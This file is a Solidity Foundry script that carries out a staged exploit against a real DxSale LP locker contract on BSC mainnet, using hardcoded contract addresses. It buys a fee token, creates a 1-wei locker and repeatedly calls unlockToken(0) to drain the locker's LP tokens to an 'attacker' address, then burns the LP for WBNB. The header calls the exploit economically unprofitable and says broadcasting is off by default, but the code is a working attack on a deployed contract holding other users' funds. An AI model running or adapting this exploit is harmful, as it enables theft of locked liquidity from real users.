// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;

// EX-06 reference execution script (BSC mainnet, chain id 56).
// The dossier finding is NO-GO economically (net ~$0.02 optimized), but this
// guarded script reproduces the live PoC path. It reads PRIVATE_KEY and STAGE
// from env; DRY-RUN is the default because broadcasting requires --broadcast
// AND CONFIRM_BROADCAST=YES in run.sh. No key is stored in this file.
//
// Stages (separate transactions because the MysterySister token enforces a
// 10-second per-address transfer cooldown):
//   STAGE=1  BUY_WEI env (default example 20000000000000 = 0.00002 BNB)
//   STAGE=2  wait >10s; add liquidity, createLocker(1 wei), loop unlockToken
//   STAGE=3  wait >10s; transfer LP to pair, burn, unwrap WBNB

interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envUint(string calldata name) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
}

interface IERC20 {
    function balanceOf(address who) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
    function transfer(address to, uint256 value) external returns (bool);
}

interface IWBNB is IERC20 {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
}

interface IPair is IERC20 {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function mint(address to) external returns (uint256 liquidity);
    function burn(address to) external returns (uint256 amount0, uint256 amount1);
    function token0() external view returns (address);
    function token1() external view returns (address);
}

interface IRouter {
    function swapExactETHForTokensSupportingFeeOnTransferTokens(
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external payable;
}

interface IDxLockLPDep {
    function lockFees() external view returns (uint256);
    function owner() external view returns (address);
    function createLocker(address _lpAddress, uint256 _locktime, uint256 _tokenAmount, string calldata _logo) external payable;
    function unlockToken(uint256 userLockerNumber) external;
    function UserLockerCount(address user) external view returns (uint256);
}

contract DxSaleExecutor {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant LOCKER = 0xEb3a9C56d963b971d320f889bE2fb8B59853e449; // DxLockLPDep, 5131 bytes
    address constant PAIR   = 0xa81ba90dC89269ca30dc8518b525ca0194E24919; // MysterySister/WBNB Pancake LP
    address constant TOKEN  = 0xA135845d026EAd657ADC0B96060a472E77b299b0; // MysterySister (9 decimals, 25% fee, 10s cooldown)
    address constant WBNB   = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    receive() external payable {}

    function run() external {
        require(block.chainid == 56, "wrong chain id: expected 56");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        uint256 stage = vm.envUint("STAGE");

        // Live-state guards before any broadcast simulation.
        require(LOCKER.code.length == 5131, "locker bytecode size changed");
        require(IDxLockLPDep(LOCKER).lockFees() == 1, "lockFees() != 1 wei");
        require(IPair(PAIR).token0() == TOKEN && IPair(PAIR).token1() == WBNB, "pair orientation changed");
        require(IERC20(PAIR).balanceOf(LOCKER) > 0, "locker has no LP to drain");
        require(IERC20(TOKEN).balanceOf(PAIR) > 0 && IERC20(WBNB).balanceOf(PAIR) > 0, "pair empty");

        vm.startBroadcast(pk);
        if (stage == 1) {
            _stage1(attacker);
        } else if (stage == 2) {
            _stage2(attacker);
        } else if (stage == 3) {
            _stage3(attacker);
        } else {
            revert("STAGE must be 1, 2 or 3");
        }
        vm.stopBroadcast();
    }

    function _stage1(address attacker) internal {
        uint256 buyWei = vm.envUint("BUY_WEI");
        require(buyWei > 0 && buyWei <= 0.001 ether, "BUY_WEI out of safety range");
        require(attacker.balance > buyWei, "attacker has insufficient BNB for BUY_WEI");
        address[] memory path = new address[](2);
        path[0] = WBNB;
        path[1] = TOKEN;
        IRouter(ROUTER).swapExactETHForTokensSupportingFeeOnTransferTokens{value: buyWei}(
            0, path, attacker, block.timestamp + 600
        );
        emit log_named_uint("stage1_buy_wei", buyWei);
        emit log_named_uint("stage1_token_balance", IERC20(TOKEN).balanceOf(attacker));
    }

    function _stage2(address attacker) internal {
        uint256 tokBal = IERC20(TOKEN).balanceOf(attacker);
        require(tokBal > 0, "no TOKEN received from stage 1 (or cooldown not elapsed)");
        require(IERC20(TOKEN).transfer(PAIR, tokBal), "token transfer to pair failed");
        (uint112 rTok, uint112 rWbnb,) = IPair(PAIR).getReserves();
        require(address(IPair(PAIR).token0()) == TOKEN, "expected TOKEN token0");
        uint256 extraTok = IERC20(TOKEN).balanceOf(PAIR) - uint256(rTok);
        require(extraTok > 0, "no extra tokens in pair");
        uint256 wbnbNeeded = (extraTok * uint256(rWbnb)) / uint256(rTok) + 1;
        require(attacker.balance >= wbnbNeeded + 1, "attacker lacks BNB for matching liquidity + fee");
        IWBNB(WBNB).deposit{value: wbnbNeeded}();
        require(IERC20(WBNB).transfer(PAIR, wbnbNeeded), "WBNB transfer to pair failed");
        uint256 mintedLP = IPair(PAIR).mint(attacker);
        require(mintedLP > 0, "mint returned 0 LP");
        require(IERC20(PAIR).approve(LOCKER, type(uint256).max), "LP approve failed");
        IDxLockLPDep(LOCKER).createLocker{value: 1}(PAIR, block.timestamp + 365 days, mintedLP, "poc");
        require(IDxLockLPDep(LOCKER).UserLockerCount(attacker) >= 1, "locker not created");
        uint256 calls;
        while (IERC20(PAIR).balanceOf(LOCKER) >= mintedLP) {
            IDxLockLPDep(LOCKER).unlockToken(0);
            calls++;
            require(calls < 100000, "unlock loop safety bound");
        }
        emit log_named_uint("stage2_minted_lp", mintedLP);
        emit log_named_uint("stage2_unlock_calls", calls);
        emit log_named_uint("stage2_locker_lp_after", IERC20(PAIR).balanceOf(LOCKER));
        emit log_named_uint("stage2_attacker_lp_after", IERC20(PAIR).balanceOf(attacker));
    }

    function _stage3(address attacker) internal {
        uint256 lpBal = IERC20(PAIR).balanceOf(attacker);
        require(lpBal > 0, "no LP to burn (did stage 2 run?)");
        require(IERC20(PAIR).transfer(PAIR, lpBal), "LP transfer to pair failed");
        (uint256 outTok, uint256 outWbnb) = IPair(PAIR).burn(attacker);
        uint256 wb = IERC20(WBNB).balanceOf(attacker);
        if (wb > 0) {
            IWBNB(WBNB).withdraw(wb);
        }
        emit log_named_uint("stage3_burn_token_out", outTok);
        emit log_named_uint("stage3_burn_wbnb_out", outWbnb);
        emit log_named_uint("stage3_final_bnb_balance", attacker.balance);
        emit log_named_address("stage3_attacker", attacker);
    }
}
